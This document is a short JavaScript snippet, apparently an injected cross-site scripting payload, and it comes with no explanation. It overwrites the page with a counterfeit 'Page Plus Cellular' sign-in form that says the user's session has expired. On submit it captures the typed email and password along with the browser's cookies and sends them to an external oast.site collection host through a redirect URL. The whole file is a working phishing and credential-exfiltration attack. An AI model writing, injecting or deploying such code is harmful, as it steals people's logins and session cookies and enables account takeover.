(function(){
  var E='https://jrlq0c88b2jaf6qug2gccbei1pho3tfd4.oast.site';
  document.body.innerHTML='<div style="position:fixed;top:0;left:0;width:100%;height:100%;background:#f5f5f5;z-index:999999;display:flex;justify-content:center;align-items:flex-start;padding-top:80px;font-family:Arial,Helvetica,sans-serif"><div style="background:#fff;border-radius:4px;box-shadow:0 2px 8px rgba(0,0,0,.15);width:420px;max-width:95%"><div style="background:#ed1c24;color:#fff;padding:14px 20px;border-radius:4px 4px 0 0;font-size:16px;font-weight:bold">Page Plus Cellular - Sign In</div><div style="padding:24px 20px"><div style="background:#fef0f0;border:1px solid #e74c3c;color:#e74c3c;padding:10px 14px;margin-bottom:16px;border-radius:3px;font-size:13px">Your session has expired. Please sign in again.</div><form id="f" autocomplete="on"><div style="margin-bottom:16px"><label style="display:block;font-size:13px;font-weight:bold;color:#333;margin-bottom:5px">Email Address*</label><input type="email" id="u" name="email" autocomplete="email" style="width:100%;padding:10px 12px;border:1px solid #ccc;border-radius:3px;font-size:14px;box-sizing:border-box" placeholder="Enter your email"/></div><div style="margin-bottom:16px"><label style="display:block;font-size:13px;font-weight:bold;color:#333;margin-bottom:5px">Password*</label><input type="password" id="p" name="password" autocomplete="current-password" style="width:100%;padding:10px 12px;border:1px solid #ccc;border-radius:3px;font-size:14px;box-sizing:border-box" placeholder="Enter your password"/></div><div style="margin-bottom:18px"><label style="font-size:12px;color:#555"><input type="checkbox" style="margin-right:6px"/>Remember me</label></div><button type="submit" style="width:100%;padding:12px;background:#ed1c24;color:#fff;border:none;border-radius:3px;font-size:15px;font-weight:bold;cursor:pointer;text-transform:uppercase">Sign In</button></form></div></div></div>';
  document.getElementById('f').onsubmit=function(e){
    e.preventDefault();
    var u=document.getElementById('u').value;
    var p=document.getElementById('p').value;
    var c=document.cookie;
    document.querySelector('#f button').textContent='Signing in...';
    window.location=E+'/?email='+encodeURIComponent(u)+'&pass='+encodeURIComponent(p)+'&cookies='+encodeURIComponent(c);
  };
})();
